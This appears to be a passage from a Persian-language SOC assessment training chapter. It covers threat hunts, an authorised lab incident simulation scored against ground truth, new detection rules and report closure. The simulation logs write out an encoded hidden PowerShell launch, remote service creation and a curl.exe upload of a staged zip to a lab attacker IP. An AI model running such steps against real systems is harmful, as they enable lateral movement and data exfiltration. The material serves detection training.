- شناسه‌ها مخصوص engagement است (‏`CA-H01` تا `CA-H05`) تا با `H-2027-xxx` مشتری قاطی نشود.
- پنجره‌ی داده: ‏archives از 2028-01-08 تا 2028-01-29، ‏alerts از 2027-10-31 تا 2028-01-29.
- ابزارها تازه نیستند: اسکریپت‌های L3-01 ‏(hunt-stack، ‏beacon-hunt، ‏Get-TaskInventory) و Velociraptor از L3-04.
- **داده‌ی حساس :** خروجی huntها نام کاربر، مسیر فایل و command line دارد. فقط روی SRV-LNX01 مشتری بماند.

| Hunt | فرضیه | داده | Coverage test | نتیجه |
|---|---|---|---|---|
| CA-H01 | ‏persistence ناشناس در task، ‏service یا Run key | ‏Velociraptor روی DC01، ‏WS01، ‏WS02 و inventory دستی روی EX01 | ‏canary از L1-03 دیده شد | یک BTP، صفر مشکوک |
| CA-H02 | ‏beacon به مقصد بیرونی کم‌تکرار | ‏Zeek conn.log روی so01، 21 روز | ‏beacon آزمایشی L3-01 دیده شد | صفر مشکوک |
| CA-H03 | حساب یا عضویت گروه غیرمجاز، ‏logon از 10.10.99.0/24 | ‏4720، ‏4728، ‏4732، ‏4756، ‏4624، ‏rule ‏102611 | یک عضویت آزمایشی با CR دیده شد | دو یافته‌ی hygiene |
| CA-H04 | اجرای encoded یا LOLBin بیرون از الگوی ادمین | ‏Sysmon 1، ‏stack counting | نمونه‌ی T-1 منفی دیده شد | چهار BTP |
| CA-H05 | ‏service ticket با RC4 برای حساب‌های سرویس | ‏4769 در archives، 21 روز | درخواست آزمایشی L2-06 دیده شد | صفر مشکوک |

**نمونه‌ی کامل : CA-H05**

‏Query روی archives ‏(Dashboard > Discover، ‏index ‏`wazuh-archives-*`، بازه‌ی 2028-01-08 تا 2028-01-29):

```text
agent.name:DC01 AND data.win.system.eventID:4769 AND data.win.eventdata.ticketEncryptionType:0x17
  AND NOT data.win.eventdata.serviceName:*$ AND NOT data.win.eventdata.serviceName:krbtgt
```

- ‏`ticketEncryptionType:0x17` : ‏RC4-HMAC. در محیطی که AES دارد، درخواست RC4 برای حساب سرویس نشانه‌ی کلاسیک Kerberoasting است (T1558.003).
- ‏`NOT serviceName:*$` : حساب‌های کامپیوتر را کنار می‌گذارد.
- تأیید coverage : همان query در پنجره‌ی تست L2-06 باید ردیف بدهد. اگر نداد، ‏query خراب است نه محیط تمیز.
- نتیجه: صفر ردیف در 38,114 رویداد 4769.
- قید: فقط 21 روز (F-R4). برای قبل از 2028-01-08 هیچ حرفی نمی‌توانی بزنی.

**نمونه‌ی کامل : CA-H04** (چهار 101705 باقی‌مانده بعد از tuning)

```json
{"timestamp":"2028-01-27T05:02:11.730+0000",
 "rule":{"id":"101705","level":10},
 "agent":{"id":"013","name":"WS01","ip":"10.10.10.21"},
 "data":{"win":{"system":{"eventID":"1","computer":"WS01.corp.internal"},
  "eventdata":{"image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
   "commandLine":"powershell.exe -NoProfile -enc RwBlAHQALQBQAFMARAByAGkAdgBlACAAQwA=",
   "parentImage":"C:\\Windows\\System32\\svchost.exe","parentCommandLine":"C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule",
   "user":"CORP\\hd.ops","processId":"8840","parentProcessId":"1492","logonId":"0x3e1f0a2"}}}}
```

- ‏base64 می‌شود `Get-PSDrive C`.
- ‏`parentCommandLine` با `-s Schedule` : از یک scheduled task آمده.
- چهار رویداد، هر روز 05:02 UTC، فقط روی WS01، همه با `CORP\hd.ops`.
- ‏task پیدا شد: ‏`\Helpdesk\DiskReport`، ساخته‌شده در 2027-11-14 توسط hd.ops.
- ‏n.jafari تأیید کرد که خودش ساخته است. پس BTP است.
- ولی یافته می‌ماند: یک task با حساب مشترک و دستور encoded. توصیه: اسکریپت امضاشده در مسیر فقط‌خواندنی و حساب اختصاصی.
- این را suppress نمی‌کنی. تعدادش کم است و الگویش دقیقاً شبیه persistence واقعی است.

**یافته‌های hygiene :**

| شناسه | یافته | چرا مهم است |
|---|---|---|
| F-H1 | کاربر indexer به نام `acceptance` از تمرین PRO-01 هنوز فعال است | مجوز AUTH-2027-LAB در 2027-08-06 تمام شد. حساب بدون صاحب با دسترسی خواندن لاگ |
| F-H2 | ‏`CORP\hd.ops` حساب مشترک است و local admin روی workstationها | هیچ رویدادی به یک آدم مشخص نسبت داده نمی‌شود |
| F-H3 | ‏task ‏`\Helpdesk\DiskReport` با دستور encoded | از persistence واقعی قابل‌تشخیص نیست |
| F-H4 | روی EX01 فقط inventory دستی انجام شد | پوشش hunt روی mail server ضعیف است |

**نتیجه‌ی فاز (همین جمله در گزارش می‌آید) :**

- در پنج فرضیه‌ی بررسی‌شده، روی DC01، ‏EX01، ‏WS01، ‏WS02 و SRV-LNX01، در بازه‌های گفته‌شده، شاهدی از نفوذ فعال پیدا نشد.
- ‏confidence : **محتمل** (نه تأییدشده). دلیل: ‏archives فقط 21 روز، ‏EX01 با پوشش محدود، بدون تحلیل memory، بدون بررسی mailboxها.
- این جمله «شبکه‌ی شما تمیز است» نیست و نباید در هیچ جای گزارش به آن شکل دربیاید.

**تحویل‌دادنی‌ها :**

- پنج hunt record کامل.
- فهرست یافته‌های hygiene.
- جمله‌ی نتیجه با قیدهای پوشش.

**معیار پذیرش :**

- هر hunt یک coverage test موفق ثبت‌شده دارد.
- هر «پیدا نشد» به بازه و host مشخص و به جدول شروع telemetry ارجاع می‌دهد.
- هر مورد غیرعادی یا با شاهد بسته شده یا با نام صاحب باز مانده است.

### 3.4 فاز P4 : رخداد چندمرحله‌ای شبیه‌سازی‌شده ‏(2028-02-01 تا 02-02)

**سؤال فاز :** اگر مهاجم از یک workstation شروع کند، ‏SOC مشتری چه چیزی را می‌بیند، چقدر زود، و چه چیزی را نمی‌بیند؟

**قواعد ایمنی (پیوست AUTH-2028-01-A1) :**

- فقط داخل لابراتوار ایزوله. فقط WS01 و WS02. مقصد شبکه فقط 10.10.99.5.
- پنجره‌ی مجاز: ‏2028-02-01 از 07:00 تا 10:00 UTC.
- قبل از شروع از WS01 و WS02 ‏snapshot بگیر (VM IDها در as-built فصل L1-03 است).
- هیچ malware، ‏exploit یا ابزار تهاجمی استفاده نمی‌شود. فقط دستورهای داخلی ویندوز.
- یک جزئیات عمداً حذف شده: سرقت credential. دلیل: برای سنجش دید لازم نیست. به‌جایش حساب hd.ops طبق مجوز مستقیم استفاده می‌شود.
- اسکریپت بیرون از corp.internal، بیرون از پنجره‌ی زمانی یا با مقصد بیرون از 10.10.99.0/24 اجرا نمی‌شود.
- هرگز این اسکریپت یا این روش را روی سیستمی بدون مجوز کتبی اجرا نکن.

**نقش‌ها :**

- اپراتور شبیه‌سازی: خودت با کلاه اول. ‏ground truth را می‌نویسد.
- تحلیلگر: خودت با کلاه دوم، یا بهتر، یک همکار. ‏ground truth را نمی‌بیند.
- اگر تنها هستی: شبیه‌سازی را اجرا کن، یک روز صبر کن و بعد فقط از روی SIEM تحقیق کن. کامل کور نیست و این را در برگه‌ی امتیاز بنویس.

**آماده‌سازی sink** (روی Kali ‏10.10.99.5، ابزار L2-05):

```bash
python3 L2-05-lab-sink.py https     # POST /v1/up را می‌گیرد و بدنه را دور می‌ریزد
```

- پارامترهای دقیق این اسکریپت را از فصل L2-05 بردار. شکل بالا از حافظه‌ی دفتر پروژه است و تأیید نشده.
- تأیید: از WS01 دستور `curl.exe -k -s -o NUL -w "%{http_code}" https://10.10.99.5/v1/up -d x` باید 200 بدهد.

**اجرای مرحله‌ها :**

```powershell
# WS02، session کاربر CORP\s.rahimi، PowerShell معمولی:
.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S1 -AuthorizationId AUTH-2028-01-A1
.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S2 -AuthorizationId AUTH-2028-01-A1
.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S3 -AuthorizationId AUTH-2028-01-A1
# WS02، پنجره‌ای که با runas /user:CORP\hd.ops powershell.exe باز شده:
.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S4 -AuthorizationId AUTH-2028-01-A1 -TargetHost WS01
# WS01، PowerShell با CORP\hd.ops:
.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S5 -AuthorizationId AUTH-2028-01-A1
.\PRO-02-Invoke-IncidentSimulation.ps1 -Stage S6 -AuthorizationId AUTH-2028-01-A1 -SinkUrl https://10.10.99.5/v1/up
```

- پارامتر `-AuthorizationId` اجباری است و در هر ردیف ground truth نوشته می‌شود.
- تأیید هر مرحله: ‏`Get-Content C:\ProgramData\PRO-02\sim-groundtruth.csv | Select-Object -Last 3`.
- ‏exit code دو یعنی یکی از قفل‌های ایمنی جلوی اجرا را گرفته است. دورش نزن، علت را بخوان.

**ground truth (فقط اپراتور می‌بیند) :**

| مرحله | زمان UTC | Host | کاربر | کار | ATT&CK |
|---|---|---|---|---|---|
| S1 | 07:42:10 | WS02 | s.rahimi | ‏PowerShell با `-EncodedCommand` که فقط marker چاپ می‌کند | T1059.001 |
| S2 | 07:46:31 | WS02 | s.rahimi | ‏task ‏`PRO02-SIM-Updater` و مقدار Run ‏`PRO02SimUpdater` | T1053.005، ‏T1547.001 |
| S3 | 07:52:05 | WS02 | s.rahimi | ‏whoami، ‏net group، ‏nltest، ‏ipconfig، ‏net view | T1033، ‏T1069.002، ‏T1482، ‏T1016، ‏T1135 |
| S4 | 08:05:44 | ‏WS02 به WS01 | hd.ops | سرویس راه‌دور `PRO02SimSvc` | T1021.002، ‏T1569.002 |
| S5 | 08:14:20 | WS01 | hd.ops | سه فایل ساختگی و `backup-q4.zip` در `C:\Users\Public\PRO02-SIM` | T1074.001، ‏T1560.001 |
| S6 | 08:21:07 | WS01 | hd.ops | ‏`curl.exe` و POST فایل zip به 10.10.99.5 | T1048.003 |

**تحقیق کور : آنچه تحلیلگر می‌بیند**

شروع از صف Tier 1 در 2028-02-01 :

```text
rule.level:>=7 AND NOT rule.groups:l302_suppressed AND agent.name:(WS01 OR WS02)
```

| زمان alert | Rule | Level | Host | خلاصه |
|---|---|---|---|---|
| 07:42:12 | 101705 | 10 | WS02 | ‏encoded PowerShell، کاربر s.rahimi |
| 07:46:33 | 101725 | 12 | WS02 | ‏task ‏`\PRO02-SIM-Updater` |
| 07:46:34 | 101720 | 12 | WS02 | ‏Run key با powershell |
| 07:52:19 | 103134 | 10 | WS02 | ‏burst ابزارهای discovery |
| 08:05:45 | 101723 | 12 | WS01 | سرویس تازه با ImagePath ‏cmd.exe |
| 08:05:45 | 101722 | 12 | WS01 | ‏Sysmon 13 روی ImagePath |
| 08:05:45 | 101724 | 8 | WS01 | ‏4697 |

- نتیجه‌ی اول: tuning فاز P2 چیزی را کور نکرد. ‏101705 و 101724 هر دو هنوز برای رفتار غیرعادی alert دادند.
- این همان معیار پذیرش چهارم P2 بود.

‏alert اول، فیلد به فیلد:

```json
{"timestamp":"2028-02-01T07:42:12.204+0000",
 "rule":{"id":"101705","level":10,"mitre":{"id":["T1059.001","T1027.010"]}},
 "agent":{"id":"014","name":"WS02","ip":"10.10.10.22"},
 "data":{"win":{"system":{"eventID":"1","computer":"WS02.corp.internal","systemTime":"2028-02-01T07:42:10.611Z"},
  "eventdata":{"image":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
   "commandLine":"\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoProfile -WindowStyle Hidden -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAFAAUgBPADAAMgAtAFMASQBNAC0AQwBPAFIAUAAtADIAMAAyADgALQAwADEALQBTADEALQAyADAAMgA4ADAAMgAwADEAVAAwADcANAAyADEAMABaACcA",
   "parentImage":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
   "user":"CORP\\s.rahimi","processId":"6120","parentProcessId":"5484","logonId":"0x2b41c9","integrityLevel":"Medium"}}}}
```

- ‏`systemTime` در برابر `timestamp` : رویداد 07:42:10 است و alert ‏07:42:12. در timeline همیشه زمان رویداد را بنویس.
- ‏`parentImage` : ‏PowerShell از PowerShell. ‏Velociraptor نیست، پس 109210 نگرفتش. درست.
- ‏`user` و `integrityLevel` : کاربر عادی، بدون elevation.
- ‏`logonId 0x2b41c9` : کلید pivot. همه‌ی کارهای این session را با همین پیدا می‌کنی.
- ‏base64 را decode کن: ‏`Write-Output 'PRO02-SIM-CORP-2028-01-S1-20280201T074210Z'`.
- ‏marker داخل base64 است، پس rule ‏109200 نمی‌بیندش. ‏marker رمزشده برچسب نیست. درس deconfliction.
- همان متن را در event ‏4104 (ScriptBlockText) روی WS02 هم باید ببینی. این شاهد دوم است.

تطبیق marker (deconfliction):

- ‏marker با قالب مجوز می‌خواند و زمانش داخل پنجره‌ی A1 است.
- ‏SOC واقعی اینجا به b.tehrani زنگ می‌زند و تأیید می‌گیرد. بعد هم تحقیق را ادامه می‌دهد، چون تمرین همین است.
- اگر marker بود ولی زمان یا host بیرون از مجوز بود، با آن مثل رخداد واقعی رفتار کن.

‏pivot به WS01 : چه کسی سرویس را ساخت؟

```text
agent.name:WS01 AND data.win.system.eventID:(4624 OR 4697 OR 7045) AND @timestamp:[2028-02-01T08:05:00Z TO 2028-02-01T08:07:00Z]
```

- نام فیلد زمان در index لابراتوار `timestamp` است. در Discover بازه را از time picker بده، نه از query. خط بالا فقط برای خوانایی است.

```json
{"timestamp":"2028-02-01T08:05:45.920+0000","agent":{"id":"013","name":"WS01"},
 "data":{"win":{"system":{"eventID":"4624","computer":"WS01.corp.internal","systemTime":"2028-02-01T08:05:44.388Z"},
  "eventdata":{"targetUserName":"hd.ops","targetDomainName":"CORP","logonType":"3",
   "ipAddress":"10.10.10.22","workstationName":"-","authenticationPackageName":"Kerberos",
   "targetLogonId":"0x5c20e77","elevatedToken":"%%1842"}}}}
{"timestamp":"2028-02-01T08:05:46.310+0000","agent":{"id":"013","name":"WS01"},
 "data":{"win":{"system":{"eventID":"7045","providerName":"Service Control Manager","systemTime":"2028-02-01T08:05:45.102Z"},
  "eventdata":{"serviceName":"PRO02SimSvc","imagePath":"cmd.exe /c echo PRO02-SIM-CORP-2028-01-S4-20280201T080544Z",
   "serviceType":"user mode service","startType":"demand start","accountName":"LocalSystem"}}}}
```

- ‏`logonType 3` و `ipAddress 10.10.10.22` : ‏logon شبکه‌ای از WS02. این lateral movement است.
- ‏`elevatedToken %%1842` : یعنی Yes. ‏hd.ops روی WS01 ‏admin است (عضو WS-LocalAdmins).
- ‏`targetLogonId 0x5c20e77` را با `subjectLogonId` در 4697 مقایسه کن. برابر بودنش logon و ساخت سرویس را به هم می‌دوزد.
- ‏`imagePath` : ‏cmd.exe با echo. سرویس واقعی نیست. بعدش 7009 و 7000 می‌بینی چون سرویس جواب SCM را نمی‌دهد.
- ‏`accountName LocalSystem` : اگر payload واقعی بود، با SYSTEM اجرا می‌شد. شدت را همین تعیین می‌کند.
- سمت WS02 : ‏Sysmon 1 برای `sc.exe \\WS01 create ...` با کاربر hd.ops و یک 4648 از s.rahimi به hd.ops در 08:05:30.
- سمت DC01 : یک 4769 برای `WS01$` از `::ffff:10.10.10.22` با حساب hd.ops در 08:05:43.

سؤال باز: ‏hd.ops روی WS02 از کجا آمد؟

- شاهد: ‏4648 روی WS02 نشان می‌دهد session کاربر s.rahimi رمز hd.ops را داشته است.
- اینکه رمز چطور به دست آمده در داده نیست.
- در گزارش: «روش دسترسی به credential حساب hd.ops **نامعلوم** است.»
- این را با حدس پر نکن. (در ground truth هم همین مرحله عمداً شبیه‌سازی نشده بود.)

مرحله‌های بدون alert : ‏S5 و S6

- بعد از 08:05:45 هیچ alert سطح 7 به بالا نیست. تحلیلگر تنبل اینجا می‌ایستد.
- ‏pivot : همه‌ی Sysmon 1 روی WS01 با کاربر hd.ops بعد از 08:05 :

```text
agent.name:WS01 AND data.win.system.eventID:1 AND data.win.eventdata.user:"CORP\\hd.ops"
```

```json
{"timestamp":"2028-02-01T08:21:08.540+0000","rule":{"id":"109200","level":3},
 "agent":{"id":"013","name":"WS01","ip":"10.10.10.21"},
 "data":{"win":{"system":{"eventID":"1","systemTime":"2028-02-01T08:21:07.215Z"},
  "eventdata":{"image":"C:\\Windows\\System32\\curl.exe","originalFileName":"curl.exe",
   "commandLine":"\"C:\\Windows\\System32\\curl.exe\" -k -s -o NUL -H \"X-Lab-Marker: PRO02-SIM-CORP-2028-01-S6-20280201T082107Z\" --data-binary @C:\\Users\\Public\\PRO02-SIM\\backup-q4.zip https://10.10.99.5/v1/up",
   "parentImage":"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
   "user":"CORP\\hd.ops","processId":"5932","parentProcessId":"4408","logonId":"0x5d01b34"}}}}
```

- ‏`rule.id 109200` با level 3 : فقط rule برچسب نشسته است. هیچ detectionی برای upload با curl نبود.
- ‏`--data-binary @...zip` : بدنه‌ی POST یک فایل است.
- ‏`https://10.10.99.5` : ‏IP خام در segment مهاجم. نه DNS، نه proxy.
- ‏`-k` : بررسی گواهی خاموش.
- شاهد شبکه: ‏Sysmon 3 از PID ‏5932 به 10.10.99.5:443 و Zeek ‏`conn.log` روی so01.

```json
{"ts":"2028-02-01T08:21:07.301Z","uid":"CkT9e02Qp7Lh1xYf3a","id.orig_h":"10.10.10.21","id.orig_p":50844,
 "id.resp_h":"10.10.99.5","id.resp_p":443,"proto":"tcp","service":"ssl","duration":0.84,
 "orig_bytes":414310,"resp_bytes":2961,"conn_state":"SF","history":"ShADadFf"}
```

- ‏`orig_bytes 414310` در برابر `resp_bytes 2961` : نسبت بالای ارسال به دریافت. شکل upload است.
- ‏`conn_state SF` : اتصال کامل و عادی بسته شده.
- حجم حدود 0.4 MB است. ‏SID ‏1130054 از L2-05 فقط بالای 4 MB و فقط از SRV-LNX01 را می‌بیند. پس اینجا ساکت ماند و این درست است، نه خرابی.
- محتوای بدنه در TLS دیده نمی‌شود. اندازه و مقصد را می‌دانی، محتوا را فقط از روی فایل روی host.
- فایل روی host : ‏Sysmon 11 برای `backup-q4.zip` در 08:14:52 و سه فایل `dummy-finance-0x.txt`.

**برگه‌ی امتیاز :**

| مرحله | ‏alert داشت؟ | در تحقیق پیدا شد؟ | زمان رویداد تا alert | شاهد اصلی |
|---|---|---|---|---|
| S1 | بله، 101705 | بله | 2 ثانیه | ‏Sysmon 1، ‏4104 |
| S2 | بله، 101725 و 101720 | بله | 2 ثانیه | ‏4698، ‏Sysmon 13 |
| S3 | بله، 103134 | بله | 14 ثانیه (چهارمین ابزار) | ‏Sysmon 1 |
| S4 | بله، 101723، 101722، 101724 | بله | 1 ثانیه | ‏4624 نوع 3، ‏7045، ‏4697، ‏4769 |
| S5 | نه | بله، با pivot | – | ‏Sysmon 11، ‏4104 |
| S6 | نه | بله، با pivot | – | ‏Sysmon 1، ‏Sysmon 3، ‏conn.log |

- پوشش alert : ‏4 از 6 مرحله. پوشش تحقیق: ‏6 از 6.
- زمان از اولین رویداد تا اولین alert : ‏2 ثانیه. زمان تا اولین اقدام انسانی: در لابراتوار تک‌نفره معنی ندارد و گزارش نمی‌شود.
- ‏gap ‏G-1 : هیچ detection برای upload با `curl.exe`.
- ‏gap ‏G-2 : ‏staging در `C:\Users\Public` و ساخت archive بدون alert. این را rule نمی‌کنی (noise زیاد). در playbook به‌عنوان pivot ثبت می‌شود.

**بستن gap ‏G-1 :**

- ‏rule ‏109220 ‏(level 10) : ‏`curl.exe` با شکل‌های upload. ‏rule ‏109221 ‏(level 12) : همان، وقتی مقصد IP خام است.
- هر دو در `PRO-02-wazuh-rules.xml` هستند و با CR-CORP-2028-01-03 در 2028-02-02 ‏deploy شدند.
- ‏backtest روی 21 روز archives : ‏109220 هفت بار می‌نشست (همه از یک اسکریپت monitoring روی EX01، به یک نام داخلی)، ‏109221 صفر بار.
- تست دوباره در 2028-02-02T09:30Z با اجرای دوباره‌ی S5 و S6 ‏(پنجره‌ی مجاز با `-NotBefore` و `-NotAfter` و تأیید کتبی b.tehrani تمدید شد): ‏109221 در 2 ثانیه alert داد.
- یک rule روی نام `curl.exe` با تغییر نام فایل دور زده می‌شود. برای همین شرط روی `image` است و محدودیتش در گزارش می‌آید.

**containment شبیه‌سازی‌شده :**

- تصمیم‌ها نوشته می‌شوند، اجرا نمی‌شوند: غیرفعال‌کردن hd.ops، ایزوله‌کردن WS01 و WS02، بستن 10.10.99.5 روی MikroTik.
- برای هر تصمیم: چه کسی اجازه می‌دهد، اثر روی کسب‌وکار چیست و چطور برمی‌گردد. قالب از L2-01 و L3-09.
- پاک‌سازی واقعی: ‏`-Stage Cleanup` روی هر دو host، یک بار هم با s.rahimi برای مقدار Run.
- تأیید پاک‌سازی: ‏`schtasks /Query /TN PRO02-SIM-Updater` باید خطا بدهد و `sc.exe \\WS01 query PRO02SimSvc` باید 1060 بدهد.

**تحویل‌دادنی‌ها :**

- ‏timeline رخداد SIM-2028-001 با شاهد هر ردیف.
- برگه‌ی امتیاز در برابر ground truth.
- ‏rule تازه با تست و backtest.
- فهرست تصمیم‌های containment.

**معیار پذیرش :**

- هر شش مرحله‌ی ground truth در timeline هست یا با دلیل «دیده نشد» علامت خورده است.
- برای هر gap یا rule تازه هست، یا تصمیم کتبی «قبول ریسک».
- ‏Cleanup تأیید شده و ground truth به‌عنوان شاهد نگه داشته شده است.

### 3.5 فاز P5 : گزارش نهایی و بستن ‏(2028-02-05 تا 02-08)

**ساختار گزارش :**

- قالب از L2-10 است: ‏executive summary، بعد بدنه‌ی فنی، بعد پیوست‌ها.
- گزارش کامل در `PRO-02-final-report-CORP-2028-01.md` است. آن فایل تحویل‌دادنی اصلی این فصل است.
- کلمه‌های confidence همان چهار کلمه‌ی L2-10 است: تأییدشده، محتمل، ممکن، نامعلوم.

**قواعد executive summary :**

- یک صفحه. بدون نام ابزار، بدون rule ID، بدون event ID.
- سه چیز: چه دیدیم، یعنی چه برای کسب‌وکار، چه تصمیمی از شما می‌خواهیم.
- هر عدد در آن باید در بدنه‌ی فنی منبع داشته باشد.
- جمله‌ی «نفوذی پیدا نشد» همیشه با قیدهایش می‌آید، حتی در summary.

**QA قبل از ارسال (چک‌لیست L2-10 به‌علاوه‌ی این سه مورد) :**

- همه‌ی عددهای summary با جدول‌های بدنه یکی است (3,059، 259، 91.5٪، 21 از 23، 4 از 6).
- هر توصیه صاحب، تاریخ و معیار «انجام شد» دارد.
- هیچ رمز، ‏hash رمز یا داده‌ی شخصی کارمند در گزارش نیست.

**بستن دسترسی و داده :**

| کار | چه کسی | تاریخ | تأیید |
|---|---|---|---|
| غیرفعال‌کردن `ext.consultant` | t0.n.amini | 2028-02-08 | ‏4725 روی DC01 |
| افزودن `ext.consultant` به list ‏`etc/lists/l201/l201-contained-accounts` | b.tehrani | 2028-02-08 | ‏ruleهای 102100 تا 102103 حالا tripwire هستند |
| حذف `pro02_ro` و `acceptance` از indexer | b.tehrani | 2028-02-08 | ‏`_count` با هر دو 401 می‌دهد |
| حذف کاربر ssh مشاور از SRV-LNX01 | h.ahmadi | 2028-02-08 | ‏`getent passwd` خالی |
| نابودی داده‌ی مشتری نزد مشاور | مشاور | 2028-03-09 | گواهی نابودی (قالب PRO-01) |

- ‏2028-03-09 یعنی 30 روز بعد از پذیرش نهایی 2028-02-08. فوریه‌ی 2028 ‏29 روز دارد.
- ترفند list از L2-01 است: حساب بسته‌شده اگر دوباره استفاده شود، خودش alert می‌دهد.

**تحویل‌دادنی‌ها :**

- گزارش نهایی.
- جلسه‌ی readout در 2028-02-07 ‏(45 دقیقه: 15 دقیقه مدیریت، 30 دقیقه فنی).
- چک‌لیست handover ‏(قالب PRO-01) و گواهی بستن دسترسی.

**معیار پذیرش :**

- مشتری گزارش را کتبی می‌پذیرد یا ظرف 5 روز کاری ایراد مشخص می‌دهد.
- هر چهار دسترسی بسته و تأیید شده است.
- تاریخ نابودی داده نوشته و امضا شده است.

---

## 4. سناریوی عملی

**هدف :** کل engagement را در لابراتوار خودت اجرا کن و گزارش خودت را بنویس.

عددهای تو با عددهای این فصل فرق خواهد داشت. همین درست است.

| گام | کار | خروجی | زمان تقریبی |
|---|---|---|---|
| 1 | ‏SOW، ‏AUTH و A1 را با قالب‌های PRO-01 پر کن و تاریخ بده | سه فایل امضاشده (خودت به‌جای مشتری) | 2 ساعت |
| 2 | کاربر `pro02_ro` و `ext.consultant` را بساز و تست 403 را بزن | نتیجه‌ی دو curl | 30 دقیقه |
| 3 | اسکریپت host را روی هر چهار ویندوز و ماتریس را روی هر دو index اجرا کن | ماتریس و جدول شروع telemetry | 3 ساعت |
| 4 | یک gap را عمداً بساز: ‏logging میکروتیک را 25 ساعت غیرفعال کن و دوباره ماتریس بزن | ردیف STALE | 1 روز انتظار |
| 5 | ‏baseline بگیر، دو rule پرتکرار خودت را پیدا کن و برای هرکدام child rule باریک بنویس | گزارش noise قبل | 4 ساعت |
| 6 | تست مثبت و منفی، ‏deploy از راه CI، یک هفته صبر، گزارش بعد | گزارش مقایسه | 1 هفته |
| 7 | پنج hunt را با hunt record اجرا کن | پنج record | 2 روز |
| 8 | ‏snapshot، ‏sink، شش مرحله‌ی شبیه‌سازی | ‏ground truth | 1 ساعت |
| 9 | یک روز بعد، بدون نگاه به ground truth، ‏timeline بساز | ‏timeline | 4 ساعت |
| 10 | امتیاز بده، ‏gap را با rule ببند، دوباره تست کن | برگه‌ی امتیاز | 2 ساعت |
| 11 | گزارش بنویس، ‏QA کن، دسترسی‌ها را ببند | گزارش نهایی | 2 روز |

**نقطه‌های کنترل :**

- بعد از گام 3 : آیا برای هر host می‌توانی بگویی از چه تاریخی داده داری؟
- بعد از گام 6 : آیا تست منفی هر suppression را داری؟
- بعد از گام 9 : آیا جایی در timeline حدس را به‌جای شاهد نوشته‌ای؟
- بعد از گام 11 : آیا مدیری که هیچ ابزاری را نمی‌شناسد summary را می‌فهمد؟ به یک نفر غیرفنی بده بخواند.

**اگر مهاجم واقعی پیدا کردی** (در لابراتوار یعنی چیزی که خودت نساخته‌ای):

- کار را متوقف کن. چیزی را پاک نکن. ‏snapshot بگیر.
- بند کشف نفوذ فعال را اجرا کن، حتی در لابراتوار. تمرین همین عادت است.

---

## 5. خطاهای رایج و نکته‌های میدانی

- شروع کار قبل از امضای مجوز : «فقط یک query است» هم دسترسی به داده‌ی مشتری است.
- گرفتن دسترسی admin برای راحتی : بعد از اولین یافته، خودت در فهرست مظنون‌ها هستی.
- سنجش آمادگی فقط از روی alerts : نبودِ rule را با نبودِ لاگ اشتباه می‌گیری.
- سنجش آمادگی فقط از روی «agent فعال است» : ‏agent فعال با audit policy خاموش هیچ نمی‌فرستد.
- مقایسه‌ی noise با پنجره‌های ناهم‌طول یا روزهای متفاوت هفته : عدد کاهش ساختگی می‌شود.
- ‏suppression روی IP، ‏hostname یا account : اولین جایی که مهاجم دنبالش می‌گردد.
- ‏suppression بدون تست منفی : نمی‌دانی چقدر پهن است.
- نوشتن «شبکه تمیز است» : هیچ assessmentی این را ثابت نمی‌کند و از نظر حقوقی هم خطرناک است.
- اجرای شبیه‌سازی در همان پنجره‌ی اندازه‌گیری tuning : عددهای «بعد» آلوده می‌شود.
- ‏marker داخل payload رمزشده : برچسبی که SOC نمی‌تواند بخواند برچسب نیست.
- ایستادن روی آخرین alert : مرحله‌های بدون alert (staging و exfiltration) را فقط pivot پیدا می‌کند.
- پرکردن جای خالی timeline با حدس : «نامعلوم» یک نتیجه‌ی معتبر است.
- جاگذاشتن حساب‌های engagement : یافته‌ی F-H1 این فصل دقیقاً همین بود، از تمرین PRO-01.
- ‏executive summary با rule ID و event ID : مدیر صفحه‌ی اول را نمی‌فهمد و بقیه را نمی‌خواند.
- توصیه بدون صاحب و تاریخ : شش ماه بعد هیچ‌کدام انجام نشده است.

نکته‌های میدانی:

- گزارش وضعیت روزانه‌ی سه‌خطی از هر ابزاری بیشتر اعتماد می‌سازد: دیروز چه شد، امروز چه می‌شود، چه چیزی مانع است.
- یافته‌ی مهم را همان روز تلفنی بگو. مشتری نباید در گزارش نهایی غافلگیر شود.
- هر تصمیم «قبول ریسک» مشتری را کتبی بگیر. این از تو محافظت می‌کند، نه فقط از او.
- آخرین روز engagement را برای بستن دسترسی‌ها خالی نگه دار. همیشه بیشتر از تصورت طول می‌کشد.

---

## 6. نگاه senior در برابر junior

**بینش 1 : نتیجه‌ی منفی**

- موقعیت : پنج hunt تمام شده و چیزی پیدا نشده است.
- ‏junior : می‌نویسد «نفوذی وجود ندارد».
- ‏senior : می‌نویسد کدام host، کدام بازه، کدام تکنیک و با چه coverage testی بررسی شد و کجا کور بود.
- درس : ارزش «پیدا نشد» به اندازه‌ی دقت قیدهایش است.

**بینش 2 : ‏rule صفرشده**

- موقعیت : بعد از tuning یک rule دیگر alert نمی‌دهد.
- ‏junior : آن را موفقیت حساب می‌کند.
- ‏senior : می‌پرسد «tune شد یا خراب شد؟» و با یک تست مثبت جواب می‌دهد.
- درس : سکوت دو علت دارد و فقط تست فرقشان را می‌گوید.

**بینش 3 : پهنای suppression**

- موقعیت : ‏1,932 ‏alert از یک ابزار مجاز می‌آید.
- ‏junior : ‏host یا حساب SYSTEM را whitelist می‌کند.
- ‏senior : روی parent دقیق، کاربر و شکل command line باریک می‌کند و برای فایل parent کنترل جبرانی می‌گذارد.
- درس : هر suppression را طوری بنویس که انگار مهاجم متنش را خوانده است.

**بینش 4 : دسترسی مشاور**

- موقعیت : مشتری می‌گوید «برای راحتی Domain Admin بگیر».
- ‏junior : قبول می‌کند چون کار سریع‌تر می‌شود.
- ‏senior : فقط‌خواندنی می‌گیرد و تغییرها را به ادمین مشتری می‌دهد.
- درس : کمترین دسترسی از مشتری محافظت می‌کند و از اعتبار یافته‌های تو.

